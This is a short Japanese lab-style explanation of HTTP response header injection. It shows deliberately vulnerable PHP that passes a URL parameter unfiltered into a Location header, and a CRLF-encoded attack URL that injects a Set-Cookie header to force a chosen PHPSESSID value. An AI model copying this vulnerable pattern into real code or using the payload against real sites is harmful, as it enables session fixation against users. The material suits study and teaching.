# HTTPヘッダインジェクション/HTTP response header injection

## 脆弱なソースコード (PHP5.1.2以下)

```
if(isset($_GET['url'])){
    header('Location: ' . $_GET['url']);
}else {
    echo "?url=http://localhost/%0d%0aSet-Cookie:+PHPSESSID%3Dhogehoge";
    highlight_file(__FILE__);
}
?>

<?php
//debug=1で設定されたCookie情報が表示される
if($_GET['debug']){
    if (isset($_COOKIE)){
        echo('<pre>');
        var_dump($_COOKIE);
        echo('</pre>');
    }
}
?>

```

## 攻撃方法

`?url=http://localhost/%0d%0aSet-Cookie:+PHPSESSID%3Dfugafuga`

で

Cookieの`PHPSESSID`に`fugafuga`が設定される

